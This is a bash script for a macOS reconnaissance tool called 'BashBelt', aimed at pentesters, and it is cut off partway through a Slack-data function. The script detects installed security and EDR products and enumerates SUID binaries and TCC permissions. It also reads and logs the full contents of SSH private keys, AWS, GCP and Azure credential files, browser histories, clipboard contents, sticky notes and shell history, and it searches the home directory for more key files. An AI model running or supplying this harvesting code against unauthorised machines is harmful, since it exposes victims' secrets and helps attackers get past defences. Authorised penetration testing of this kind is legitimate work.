#!/bin/bash

# Global Variables
SCRIPT_NAME="BashBelt"
VERSION="0.2"
OUTPUT_DIR="bashbelt_results_$(date +%Y%m%d_%H%M%S)"
LOG_DIR="$OUTPUT_DIR/logs"

# Color Codes for Output
GREEN="\033[32m"
YELLOW="\033[33m"
RED="\033[31m"
CYAN="\033[36m"
NC="\033[0m" # No Color


check_suid_sgid() {
    local module="suid_sgid"
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Enumerating SUID and SGID Binaries (Smart Scan)${NC}"

    # Define common system paths to scan
    local paths=(
        "/bin"
        "/sbin"
        "/usr/bin"
        "/usr/sbin"
        "/usr/local/bin"
        "/usr/local/sbin"
    )

    # A minimal baseline list of known SUID/SGID binaries on macOS
    # This is incomplete, but you can expand it.
    local -A baseline
    baseline["/usr/bin/passwd"]="true"
    baseline["/usr/bin/at"]="true"
    baseline["/usr/bin/crontab"]="true"
    baseline["/usr/bin/chsh"]="true"
    baseline["/usr/bin/chfn"]="true"
    # add more known system SUID/SGID binaries here ...

    for p in "${paths[@]}"; do
        if [[ -d "$p" ]]; then
            # Use ls -l to see perms, skip the rest
            while IFS= read -r line; do
                # Example line: -r-s--x--x   1 root  wheel   298400 Mar 29  2022 ping
                # We can parse the permission bits:
                perms=$(echo "$line" | awk '{print $1}') 
                file=$(echo "$line"  | awk '{for (i=9; i<=NF; i++) printf $i " "; print ""}')
                
                # Check if it’s SUID or SGID
                if [[ "$perms" =~ ^-..s ]]; then
                    # SUID
                    # Reconstruct full path
                    local full_path="$p/${file}"
                    if [[ -z "${baseline["$full_path"]}" ]]; then
                        log_to_file "$module" "${RED}[!] Unusual SUID binary: $full_path${NC}"
                    else
                        log_to_file "$module" "[+] Known SUID binary: $full_path"
                    fi
                elif [[ "$perms" =~ ^-.{3}s ]]; then
                    # SGID
                    local full_path="$p/${file}"
                    if [[ -z "${baseline["$full_path"]}" ]]; then
                        log_to_file "$module" "${RED}[!] Unusual SGID binary: $full_path${NC}"
                    else
                        log_to_file "$module" "[+] Known SGID binary: $full_path"
                    fi
                fi
            done < <(ls -l "$p" 2>/dev/null)
        fi
    done

    # Optionally, to go deeper if you’re root or truly need thoroughness,
    # you could fallback to something like:
    # if (( EUID == 0 )); then
    #     # run a broader find / -type f ... (with care)
    # fi

    log_to_file "$module" "${YELLOW}##########################################${NC}"
}


# Setup logging system
setup_logging() {
    mkdir -p "$LOG_DIR"
    echo -e "${GREEN}[+] Log files will be saved to: $LOG_DIR${NC}"
}

# Function to log to both console and file
# At the beginning of the script, after the global variables:
QUIET_MODE=false

# Then modify the log_to_file function (around line 23):
log_to_file() {
    local module=$1
    local message=$2
    local logfile="$LOG_DIR/${module}.log"
    
    # Only show message on console if not in quiet mode
    if [[ "$QUIET_MODE" != "true" ]]; then
        echo -e "$message"
    fi
    
    # Always write to the log file (without color codes)
    echo "$message" | sed 's/\x1B\[[0-9;]\{1,\}[A-Za-z]//g' >> "$logfile"
}

print_banner() {
    echo -e "\033[36m"
    cat << "EOF"

__________               .__   __________       .__   __   
\______   \_____    _____|  |__\______   \ ____ |  |_/  |_ 
 |    |  _/\__  \  /  ___/  |  \|    |  _// __ \|  |\   __\
 |    |   \ / __ \_\___ \|   Y  \    |   \  ___/|  |_|  |  
 |______  /(____  /____  >___|  /______  /\___  >____/__|  
        \/      \/     \/     \/       \/     \/           

           Bash-based macOS Recon Tool for Pentesters
                  Inspired by SwiftBelt 🔥
EOF
    echo -e "\033[0m"
}

safe_copy() {
    local src="$1"
    local dest="$2"

    if [[ -f "$src" ]]; then
        local file_content
        file_content=$(< "$src") || { echo "Error reading source file: $src"; return 1; }
        printf '%s' "$file_content" > "$dest" || { echo "Error writing to destination: $dest"; return 1; }
    else
        echo "Source file $src does not exist."
        return 1
    fi
}


# ✅ Full Disk Access Check
check_fda() {
    local module="fda"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Full Disk Access Check:${NC}"

    p1=0
    username=$(whoami)

    query_results=$(mdfind "kMDItemDisplayName == 'TCC.db'")

    while IFS= read -r path; do
        if [[ "$path" == "/Users/$username/Library/Application Support/com.apple.TCC/TCC.db" ]]; then
            ((p1++))
        fi
    done <<< "$query_results"

    if [[ $p1 -gt 0 ]]; then
        log_to_file "$module" "${GREEN}[+] Your app context HAS Full Disk Access${NC}"
    else
        log_to_file "$module" "${YELLOW}[-] Your app context DOES NOT have Full Disk Access${NC}"
    fi
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

# ✅ Security Tools Check
check_security_tools() {
    local module="security_tools"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Security Tools Found:${NC}"

    found=0

    # Get list of running processes
    processes=$(ps aux)

    # Security tools: "Tool Name|Process Name|File Path 1|File Path 2"
    SECURITY_TOOLS=(
        "Carbon Black OSX Sensor|CbOsxSensorService|/Applications/CarbonBlack/CbOsxSensorService"
        "Carbon Black Defense|CbDefense|/Applications/Confer.app"
        "ESET Antivirus|ESET|eset|/Library/Application Support/com.eset.remoteadministrator.agent"
        "Little Snitch|Littlesnitch|Snitch|/Library/Little Snitch/"
        "FireEye HX Agent|xagt|/Library/FireEye/xagt"
        "Crowdstrike Falcon|falcond|/Library/CS/falcond|/Applications/Falcon.app/Contents/Resources"
        "OpenDNS Client|OpenDNS|opendns|/Library/Application Support/OpenDNS Roaming Client/dns-updater"
        "SentinelOne|SentinelOne|sentinelone"
        "GlobalProtect VPN|GlobalProtect|PanGPS|/Library/Logs/PaloAltoNetworks/GlobalProtect|/Library/PaloAltoNetworks"
        "Pulse VPN|HostChecker|pulsesecure|Pulse-Secure|/Applications/Pulse Secure.app"
        "Cisco AMP|AMP-for-Endpoints|/opt/cisco/amp"
        "JAMF|jamf|/usr/local/bin/jamf|/usr/local/jamf"
        "Malwarebytes|Malwarebytes|/Library/Application Support/Malwarebytes"
        "osquery|osqueryi|/usr/local/bin/osqueryi"
        "Sophos AV|Sophos|/Library/Sophos Anti-Virus/"
        "LuLu Firewall|lulu|/Library/Objective-See/Lulu|/Applications/LuLu.app"
        "Do Not Disturb|dnd|/Library/Objective-See/DND|/Applications/Do Not Disturb.app/"
        "WhatsYourSign|WhatsYourSign|/Applications/WhatsYourSign.app"
        "Knock Knock|KnockKnock|/Applications/KnockKnock.app"
        "ReiKey|reikey|/Applications/ReiKey.app"
        "OverSight|OverSight|/Applications/OverSight.app"
        "KextViewr|KextViewr|/Applications/KextViewr.app"
        "BlockBlock|blockblock|/Applications/BlockBlock Helper.app"
        "Netiquette|Netiquette|/Applications/Netiquette.app"
        "ProcessMonitor|processmonitor|/Applications/ProcessMonitor.app"
        "FileMonitor|filemonitor|/Applications/FileMonitor.app"
    )

    # Check each tool
    for entry in "${SECURITY_TOOLS[@]}"; do
        IFS="|" read -r tool_name process_1 process_2 file_1 file_2 <<< "$entry"

    # Improved process detection
  if [[ -n "$process" ]] && pgrep -f "$process" > /dev/null; then
            log_to_file "$module" "${GREEN}[+] $tool_name detected (running process)${NC}"
            found=1
        fi



#        # Check running processes
#        if echo "$processes" | grep -qE "$process_1|$process_2"; then
#            log_to_file "$module" "${GREEN}[+] $tool_name detected (running process)${NC}"
#            found=1
#        fi
#
        # Check installed files
        if [[ -e "$file_1" || -e "$file_2" ]]; then
            log_to_file "$module" "${GREEN}[+] $tool_name detected (installed file)${NC}"
            found=1
        fi
    done

    # No security tools found
    if [[ $found -eq 0 ]]; then
        log_to_file "$module" "${RED}[-] No security products found.${NC}"
    fi

    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_system_info() {
    local module="system_info"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> System Information:${NC}"

    # Hostname
    log_to_file "$module" "${GREEN}[+] Hostname:${NC} $(hostname)"

    # macOS Version
    log_to_file "$module" "${GREEN}[+] macOS Version:${NC} $(sw_vers -productVersion)"

    # Kernel Info
    log_to_file "$module" "${GREEN}[+] Kernel Version:${NC} $(uname -r)"

    # Hardware Model
    hw_model=$(sysctl -n hw.model)
    log_to_file "$module" "${GREEN}[+] Hardware Model:${NC} $hw_model"

    if [[ "$hw_model" != *"Mac"* ]]; then
        log_to_file "$module" "${RED}[-] Host IS running in a VM (based on hardware model: $hw_model)${NC}"
    else
        log_to_file "$module" "${GREEN}[+] Host is a physical machine (not a VM)${NC}"
    fi

    # Last Boot Time
    boot_time=$(sysctl -n kern.boottime | awk '{print $4}' | tr -d ',')
    log_to_file "$module" "${GREEN}[+] Last Boot Time:${NC} $(date -r "$boot_time" '+%Y-%m-%d %H:%M:%S')"

    # Idle Time
    idle_time=$(/usr/sbin/ioreg -c IOHIDSystem | awk '/HIDIdleTime/ {print $NF/1000000000; exit}')
    log_to_file "$module" "${GREEN}[+] Idle Time (seconds):${NC} $idle_time"

    # Internal IP Addresses
    log_to_file "$module" "${GREEN}[+] Internal IP Addresses:${NC}"
    ifconfig | awk '/inet /{print $2}' | grep -v "127.0.0.1" | while read -r ip; do
        log_to_file "$module" "  $ip"
    done

    # Wi-Fi SSID
    wifi_ssid=$(networksetup -getairportnetwork en0 2>/dev/null | awk -F': ' '{print $2}')
    if [[ -n "$wifi_ssid" ]]; then
        log_to_file "$module" "${GREEN}[+] Connected Wi-Fi SSID:${NC} $wifi_ssid"
    else
        log_to_file "$module" "${RED}[-] No active Wi-Fi connection${NC}"
    fi

    # Active Directory Binding Check
    log_to_file "$module" "${GREEN}[+] Checking for Active Directory binding...${NC}"
    od_nodes=$(dscl localhost -list /Active\ Directory 2>/dev/null)
    if [[ -n "$od_nodes" ]]; then
        log_to_file "$module" "${GREEN}[+] Host is joined to Active Directory:${NC}"
        log_to_file "$module" "$od_nodes"
    elif [[ -e "/Applications/NoMAD.app" ]]; then
        log_to_file "$module" "${GREEN}[+] NoMAD found - Host is likely using AD authentication${NC}"
    else
        log_to_file "$module" "${RED}[-] No direct AD binding found on this host${NC}"
    fi

    # Environment Variables
    log_to_file "$module" "${GREEN}[+] Environment Variables:${NC}"
    printenv | grep -E '(__CFBundleIdentifier|XPC_SERVICE_NAME|PACKAGE_PATH)' | while read -r env_var; do
        log_to_file "$module" "  $env_var"
    done

    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_screen_lock() {
    local module="screen_lock"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Screen Lock Status:${NC}"
    
    screen_status=$(ioreg -n Root -d1 -a | grep -q "CGSSessionScreenIsLocked" && echo "locked" || echo "unlocked")

    if [[ "$screen_status" == "locked" ]]; then
        log_to_file "$module" "${GREEN}[+] The screen IS currently locked${NC}"
    else
        log_to_file "$module" "${RED}[-] The screen is NOT locked${NC}"
    fi
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_running_apps() {
    local module="running_apps"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Running Applications:${NC}"

    ps -Ao pid,comm | while read -r pid process; do
        [[ "$pid" == "PID" ]] && continue  # Skip header
        
        # Get process path (if available)
        app_path=$(mdfind -onlyin /Applications "kMDItemFSName == '${process}'" | head -n 1)
        [[ -z "$app_path" ]] && app_path="Unknown"

        # Get process launch time
        launch_time=$(ps -p "$pid" -o lstart= 2>/dev/null || echo "Unknown")
        [[ -z "$launch_time" ]] && launch_time="Unknown"

        log_to_file "$module" "${GREEN}[+] Process:${NC} $process"
        log_to_file "$module" "    ${GREEN}PID:${NC} $pid"
        log_to_file "$module" "    ${GREEN}Path:${NC} $app_path"
        log_to_file "$module" "    ${GREEN}Launch Time:${NC} $launch_time"
        log_to_file "$module" ""
    done

    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_tcc_accessibility() {
    local module="tcc_accessibility"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Checking Accessibility TCC Permissions...${NC}"

    TCC_DB="/Library/Application Support/com.apple.TCC/TCC.db"
    SERVICE="kTCCServiceAccessibility"

    if [[ -f "$TCC_DB" ]]; then
        permission_status=$(sqlite3 "$TCC_DB" "SELECT allowed FROM access WHERE service='$SERVICE' AND client='com.apple.Terminal';" 2>/dev/null)

        if [[ "$permission_status" == "1" ]]; then
            log_to_file "$module" "${GREEN}[+] Terminal HAS Accessibility TCC permissions!${NC}"
        else
            log_to_file "$module" "${RED}[-] Terminal does NOT have Accessibility TCC permissions!${NC}"
        fi
    else
        log_to_file "$module" "${RED}[-] Unable to check TCC database. Try running with sudo.${NC}"
    fi

    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_local_users() {
    local module="local_users"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Local User Account Info:${NC}"

    user_dir="/Users/"

    if [[ -d "$user_dir" ]]; then
        local_users=$(ls "$user_dir")

        if [[ -n "$local_users" ]]; then
            log_to_file "$module" "${GREEN}[+] Local users found:${NC}"
            log_to_file "$module" "$local_users"
        else
            log_to_file "$module" "${RED}[-] No local users found.${NC}"
        fi
    else
        log_to_file "$module" "${RED}[-] Unable to access /Users directory.${NC}"
    fi

    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_browser_history() {
    local module="browser_history"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Extracting Browser & Quarantine History:${NC}"

    local username=$(whoami)

    # 1️⃣ **Quarantine Events History**
    local quarantine_db="$HOME/Library/Preferences/com.apple.LaunchServices.QuarantineEventsV2"
    if [[ -f "$quarantine_db" ]]; then
        log_to_file "$module" "\n${GREEN}[+] Quarantine History Found${NC}"
        sqlite3 "$quarantine_db" "SELECT datetime(LSQuarantineTimeStamp, 'unixepoch'), LSQuarantineAgentBundleIdentifier, LSQuarantineDataURLString, LSQuarantineOriginURLString FROM LSQuarantineEvent WHERE LSQuarantineDataURLString IS NOT NULL ORDER BY LSQuarantineTimeStamp;" | while IFS='|' read -r date app file origin; do
            log_to_file "$module" "Date: $date | App: $app | File: $file | Origin: $origin"
        done
    else
        log_to_file "$module" "${RED}[-] Quarantine database not found.${NC}"
    fi

    # 2️⃣ **Safari History**
    local safari_db="$HOME/Library/Safari/History.db"
    if [[ -f "$safari_db" ]]; then
        log_to_file "$module" "\n${GREEN}[+] Safari History Found${NC}"
        sqlite3 "$safari_db" "SELECT datetime(history_visits.visit_time + 978307200, 'unixepoch'), history_items.url FROM history_visits JOIN history_items ON history_visits.history_item = history_items.id ORDER BY history_visits.visit_time;" | while IFS='|' read -r date url; do
            log_to_file "$module" "Date: $date | URL: $url"
        done
    else
        log_to_file "$module" "${RED}[-] Safari history database not found.${NC}"
    fi

    # 3️⃣ **Chrome History**
    local chrome_dir="$HOME/Library/Application Support/Google/Chrome"
    if [[ -d "$chrome_dir" ]]; then
        for profile in "$chrome_dir"/{Default,Profile*}; do
            local history_db="$profile/History"
            if [[ -f "$history_db" ]]; then
                log_to_file "$module" "\n${GREEN}[+] Chrome History Found in Profile: ${profile##*/}${NC}"
                sqlite3 "$history_db" "SELECT datetime(last_visit_time/1000000-11644473600, 'unixepoch'), url, title FROM urls ORDER BY last_visit_time;" | while IFS='|' read -r date url title; do
                    log_to_file "$module" "Date: $date | URL: $url | Title: $title"
                done
            fi
        done
    else
        log_to_file "$module" "${RED}[-] Chrome directory not found.${NC}"
    fi

    # 4️⃣ **Firefox History**
    local firefox_dir="$HOME/Library/Application Support/Firefox/Profiles"
    if [[ -d "$firefox_dir" ]]; then
        for profile in "$firefox_dir"/*; do
            local history_db="$profile/places.sqlite"
            if [[ -f "$history_db" ]]; then
                log_to_file "$module" "\n${GREEN}[+] Firefox History Found in Profile: ${profile##*/}${NC}"
                sqlite3 "$history_db" "SELECT datetime(visit_date/1000000, 'unixepoch'), url FROM moz_places, moz_historyvisits WHERE moz_places.id = moz_historyvisits.place_id ORDER BY visit_date;" | while IFS='|' read -r date url; do
                    log_to_file "$module" "Date: $date | URL: $url"
                done
            fi
        done
    else
        log_to_file "$module" "${RED}[-] Firefox profiles directory not found.${NC}"
    fi

    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_chrome_bookmarks() {
    local module="chrome_bookmarks"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Chrome Bookmarks:${NC}"

    local chrome_bookmarks="$HOME/Library/Application Support/Google/Chrome/Default/Bookmarks"
    
    if [[ -f "$chrome_bookmarks" ]]; then
        log_to_file "$module" "${GREEN}[+] Chrome Bookmarks Found:${NC}"
        
        # Parse the JSON file to extract bookmark names and URLs
        log_to_file "$module" "${GREEN}Bookmark Name | URL${NC}"
        grep -A 2 '"type": "url"' "$chrome_bookmarks" | \
        grep -E '"name"|"url"' | \
        sed 's/"name": "\(.*\)",/\1/' | \
        sed 's/"url": "\(.*\)"/\1/' | \
        paste -d "|" - - | \
        column -t -s "|" | while read -r line; do
            log_to_file "$module" "$line"
        done
        
        log_to_file "$module" "${GREEN}[+] Full bookmarks file content:${NC}"
        log_to_file "$module" "$(cat "$chrome_bookmarks")"
    else
        log_to_file "$module" "${RED}[-] Chrome Bookmarks file not found.${NC}"
    fi

    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_clipboard_history() {
    local module="clipboard_history"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Clipboard Dump:${NC}"

    # Extract current clipboard contents
    clipboard_current=$(pbpaste)
    if [[ -n "$clipboard_current" ]]; then
        log_to_file "$module" "${GREEN}[+] Current Clipboard:${NC}\n$clipboard_current"
    else
        log_to_file "$module" "${RED}[-] Clipboard is empty.${NC}"
    fi

    # Look for clipboard history sources
    log_to_file "$module" "${YELLOW}Checking for clipboard history sources...${NC}"

    # Alfred Clipboard History
    alfred_db="$HOME/Library/Application Support/Alfred/Databases/clipboard.alfdb"
    if [[ -f "$alfred_db" ]]; then
        log_to_file "$module" "${GREEN}[+] Alfred clipboard history found.${NC}"
        sqlite3 "$alfred_db" "SELECT item, ts FROM clipboard ORDER BY ts DESC LIMIT 10;" 2>/dev/null | while read -r line; do
            log_to_file "$module" "$line"
        done
    else
        log_to_file "$module" "${RED}[-] No Alfred clipboard history found.${NC}"
    fi

    # LaunchBar Clipboard History
    launchbar_db="$HOME/Library/Application Support/LaunchBar/ClipboardHistory.db"
    if [[ -f "$launchbar_db" ]]; then
        log_to_file "$module" "${GREEN}[+] LaunchBar clipboard history found.${NC}"
        sqlite3 "$launchbar_db" "SELECT content, timestamp FROM clipboard_history ORDER BY timestamp DESC LIMIT 10;" 2>/dev/null | while read -r line; do
            log_to_file "$module" "$line"
        done
    else
        log_to_file "$module" "${RED}[-] No LaunchBar clipboard history found.${NC}"
    fi

    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_credentials() {
    local module="credentials"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Searching for SSH, AWS, Azure, and Cloud Credentials:${NC}"

    local username=$(whoami)
    local ssh_dir="$HOME/.ssh"
    local aws_dir="$HOME/.aws"
    local gcp_db="$HOME/.config/gcloud/credentials.db"
    local azure_dir="$HOME/.azure"
    local found_credentials=false

    # 1️⃣ **SSH Keys**
    if [[ -d "$ssh_dir" ]]; then
        log_to_file "$module" "\n${GREEN}[+] SSH Keys Found:${NC}"
        find "$ssh_dir" -type f | while read -r file; do
            log_to_file "$module" "${GREEN}[+] $file:${NC}"
            log_to_file "$module" "$(cat "$file")"
            log_to_file "$module" ""
        done
        found_credentials=true
    else
        log_to_file "$module" "${RED}[-] No SSH keys found in ~/.ssh.${NC}"
    fi

    # 2️⃣ **AWS Credentials**
    if [[ -d "$aws_dir" ]]; then
        log_to_file "$module" "\n${GREEN}[+] AWS Credentials Found:${NC}"
        find "$aws_dir" -type f | while read -r file; do
            log_to_file "$module" "${GREEN}[+] $file:${NC}"
            log_to_file "$module" "$(cat "$file")"
            log_to_file "$module" ""
        done
        found_credentials=true
    else
        log_to_file "$module" "${RED}[-] No AWS credentials found.${NC}"
    fi

    # 3️⃣ **Google Cloud (GCP) Credentials**
    if [[ -f "$gcp_db" ]]; then
        log_to_file "$module" "\n${GREEN}[+] Google Cloud Credentials Found:${NC}"
        sqlite3 "$gcp_db" "SELECT * FROM credentials;" 2>/dev/null | while IFS='|' read -r account_id value; do
            log_to_file "$module" "Account ID: $account_id | Value: $value"
        done
        found_credentials=true
    else
        log_to_file "$module" "${RED}[-] No GCP credentials found.${NC}"
    fi

    # 4️⃣ **Azure Credentials**
    if [[ -d "$azure_dir" ]]; then
        log_to_file "$module" "\n${GREEN}[+] Azure Credentials Found:${NC}"
        
        for file in "$azure_dir"/azureProfile.json "$azure_dir"/accessTokens.json; do
            if [[ -f "$file" ]]; then
                log_to_file "$module" "${GREEN}[+] $file:${NC}"
                log_to_file "$module" "$(cat "$file")"
                log_to_file "$module" ""
            else
                log_to_file "$module" "${RED}[-] $file not found.${NC}"
            fi
        done
        found_credentials=true
    else
        log_to_file "$module" "${RED}[-] No Azure credentials found.${NC}"
    fi

    # Always perform deep credential search without prompting
    log_to_file "$module" "\n${YELLOW}[*] Performing deep credential search...${NC}"
    
    # Deep credential search (integrated directly)
    local search_paths=("$HOME" "/etc/ssh")
    
    for path in "${search_paths[@]}"; do
        log_to_file "$module" "${CYAN}[*] Searching: $path${NC}"
        find "$path" -type f \( \
            -name "id_rsa" -o \
            -name "id_dsa" -o \
            -name "id_ecdsa" -o \
            -name "id_ed25519" -o \
            -name "config" -o \
            -name "credentials" -o \
            -name "accessTokens.json" -o \
            -name "azureProfile.json" \
        \) 2>/dev/null | while read -r file; do
            # Skip files we've already processed
            if [[ "$file" == "$ssh_dir"/* || "$file" == "$aws_dir"/* || "$file" == "$azure_dir"/* ]]; then
                continue
            fi
            
            log_to_file "$module" "${GREEN}[+] Found additional credential file: $file${NC}"
            log_to_file "$module" "$(cat "$file")"
            log_to_file "$module" ""
            found_credentials=true
        done
    done

    if ! $found_credentials; then
        log_to_file "$module" "${YELLOW}[-] No credentials found in any location.${NC}"
    fi

    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_unsaved_textedit_docs() {
    local module="textedit_docs"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Searching for Unsaved TextEdit Documents:${NC}"

    autosave_dir="$HOME/Library/Containers/com.apple.TextEdit/Data/Library/Autosave Information"

    if [[ ! -d "$autosave_dir" ]]; then
        log_to_file "$module" "${RED}[-] Autosave directory not found.${NC}"
        log_to_file "$module" "${YELLOW}##########################################${NC}"
        return
    fi

    found=0
    current_time=$(date +%s)

    for file in "$autosave_dir"/*; do
        [[ ! -e "$file" ]] && continue  # Skip if the file is missing (shouldn't happen)
        
        # Get last modified time (in seconds since epoch)
        modified_time=$(stat -f "%m" "$file" 2>/dev/null)
        age=$((current_time - modified_time))
        days_old=$((age / 86400))

        # Skip old files unless --all flag is used
        if [[ "$1" != "--all" && $days_old -gt 7 ]]; then
            continue
        fi

        found=1
        log_to_file "$module" "${GREEN}[+] Found unsaved file:${NC} $(basename "$file") (Last Modified: ${days_old} days ago)"

        # If it's a plain text file, show a preview
        if [[ "$file" == *.txt ]]; then
            log_to_file "$module" "${YELLOW}[~] Preview:${NC}"
            head -n 5 "$file" 2>/dev/null | sed 's/^/    /' | while read -r line; do
                log_to_file "$module" "$line"
            done
        fi

        # If it's an .rtfd bundle, list text contents
        if [[ "$file" == *.rtfd ]]; then
            log_to_file "$module" "${YELLOW}[~] Contents in RTFD bundle:${NC}"
            find "$file" -type f -exec basename {} \; | sed 's/^/    /' | while read -r line; do
                log_to_file "$module" "$line"
            done
        fi
    done

    if [[ $found -eq 0 ]]; then
        log_to_file "$module" "${RED}[-] No recent unsaved TextEdit documents found.${NC}"
    fi
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_sticky_notes() {
    local module="sticky_notes"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Extracting Sticky Notes (macOS Stickies):${NC}"

    stickies_db="$HOME/Library/Containers/com.apple.Stickies/Data/Library/StickiesDatabase"

    if [[ ! -f "$stickies_db" ]]; then
        log_to_file "$module" "${RED}[-] Stickies database not found.${NC}"
        log_to_file "$module" "${YELLOW}##########################################${NC}"
        return
    fi

    found=0
    current_time=$(date +%s)

    sqlite3 "$stickies_db" "SELECT ZTITLE, ZCONTENT, ZMODIFICATIONDATE FROM ZSTICKYNOTE;" 2>/dev/null | while IFS='|' read -r title content mod_date; do
        [[ -z "$title" && -z "$content" ]] && continue  # Skip empty notes
        
        # Convert macOS epoch (seconds since 2001) to Unix epoch
        mod_unix=$((mod_date + 978307200))
        age=$((current_time - mod_unix))
        days_old=$((age / 86400))

        # Skip old notes unless --all flag is used
        if [[ "$1" != "--all" && $days_old -gt 7 ]]; then
            continue
        fi

        found=1
        log_to_file "$module" "${GREEN}[+] Sticky Note:${NC} $title (Modified: ${days_old} days ago)"
        log_to_file "$module" "${YELLOW}[~] Preview:${NC}"
        echo -e "$content" | head -n 5 | sed 's/^/    /' | while read -r line; do
            log_to_file "$module" "$line"
        done
        log_to_file "$module" ""
    done

    if [[ $found -eq 0 ]]; then
        log_to_file "$module" "${RED}[-] No recent Sticky Notes found.${NC}"
    fi
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_stickies() {
    local module="stickies"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Checking for Stickie Note contents:${NC}"

    stickies_dir="$HOME/Library/Containers/com.apple.Stickies/Data/Library/Stickies"
    found=0

    if [[ -d "$stickies_dir" ]]; then
        stickie_files=("$stickies_dir"/*)
        if [[ ${#stickie_files[@]} -gt 1 ]]; then
            log_to_file "$module" "${GREEN}[+] Stickie Files Found!${NC}"
            log_to_file "$module" "Stickie Note Contents:"

            # Loop through .rtfd directories
            for file in "${stickie_files[@]}"; do
                if [[ -d "$file" && "$file" == *.rtfd ]]; then
                    txt_file="$file/TXT.rtf"

                    if [[ -f "$txt_file" ]]; then
                        log_to_file "$module" "${GREEN}[+] Extracted from: ${file##*/}${NC}"
                        log_to_file "$module" "$(cat "$txt_file")"
                        log_to_file "$module" ""
                        found=1
                    fi
                fi
            done
        fi
    fi

    if [[ $found -eq 0 ]]; then
        log_to_file "$module" "${YELLOW}[-] No Stickie file contents found on this host${NC}"
    fi

    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_shell_history() {
    local module="shell_history"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Extracting Shell History (Bash/Zsh/Fish):${NC}"

    local username=$(whoami)
    local found_history=false
    
    # Identify default shell
    user_shell=$(basename "$SHELL")
    
    #  Live History (current session)
    log_to_file "$module" "${GREEN}[+] Last 50 Commands from Active Session:${NC}"
    history | tail -n 50 2>/dev/null | while read -r line; do
        log_to_file "$module" "$line"
    done
    log_to_file "$module" ""
    found_history=true

    #  Bash History
    if [[ -f "$HOME/.bash_history" ]]; then
        log_to_file "$module" "${GREEN}[+] Bash History Found:${NC}"
        nl "$HOME/.bash_history" | tail -n 50 | while read -r line; do
            log_to_file "$module" "$line"
        done
        log_to_file "$module" ""
        found_history=true
    else
        log_to_file "$module" "${RED}[-] No Bash history found.${NC}"
    fi

    #  Zsh History
    if [[ -f "$HOME/.zsh_history" ]]; then
        log_to_file "$module" "${GREEN}[+] Zsh History Found:${NC}"
        nl "$HOME/.zsh_history" | tail -n 50 | while read -r line; do
            log_to_file "$module" "$line"
        done
        log_to_file "$module" ""
        found_history=true
    else
        log_to_file "$module" "${RED}[-] No Zsh history found.${NC}"
    fi

    #  Fish Shell History
    if [[ -f "$HOME/.local/share/fish/fish_history" ]]; then
        log_to_file "$module" "${GREEN}[+] Fish Shell History Found:${NC}"
        nl "$HOME/.local/share/fish/fish_history" | tail -n 50 | while read -r line; do
            log_to_file "$module" "$line"
        done
        log_to_file "$module" ""
        found_history=true
    else
        log_to_file "$module" "${RED}[-] No Fish shell history found.${NC}"
    fi

    log_to_file "$module" "${YELLOW}##########################################${NC}"
}

check_slack_data() {
    local module="slack_data"
    
    log_to_file "$module" "${YELLOW}##########################################${NC}"
    log_to_file "$module" "${YELLOW}==> Slack Info:${NC}"

    local slack_dir="$HOME/Library/Application Support/Slack"
    local slack_downloads="$slack_dir/storage/slack-downloads"
    local slack_workspaces="$slack_dir/storage/slack-workspaces"
    local cookies_db="$slack_dir/Cookies"
    local found_slack_data=false

    if [[ -d "$slack_dir" ]]; then
        log_to_file "$module" "${GREEN}[+] Slack found on this host!${NC}"
        
        # 1. Extract Slack Downloads
        if [[ -f "$slack_downloads" ]]; then
            log_to_file "$module" "${YELLOW}-->Found slack-downloads file${NC}"
            log_to_file "$module" "${YELLOW}---->Downloads content of interest:${NC}"
            
            # Extract URLs and file paths from slack-downloads
            cat "$slack_downloads" | tr ',' '\n' | while read -r line; do
                if [[ "$line" == *"http"* ]]; then
                    log_to_file "$module" "$line"
                fi
                if [[ "$line" == *"/Users/"* ]]; then
                    log_to_file "$module" "${CYAN}==>${NC} $line"
                fi
            done
            found_slack_data=true
        else
            log_to_file "$module" "${RED}[-] No slack-downloads file found${NC}"
        fi
        
        # 2. Extract Slack Workspaces
        if [[ -f "$slack_workspaces" ]]; then
            log_to_file "$module" ""
            log_to_file "$module" "${YELLOW}-->Found slack-workspaces file${NC}"
            log_to_file "$module" "${YELLOW}---->Workspaces info of interest:${NC}"
            
            # Extract workspace information
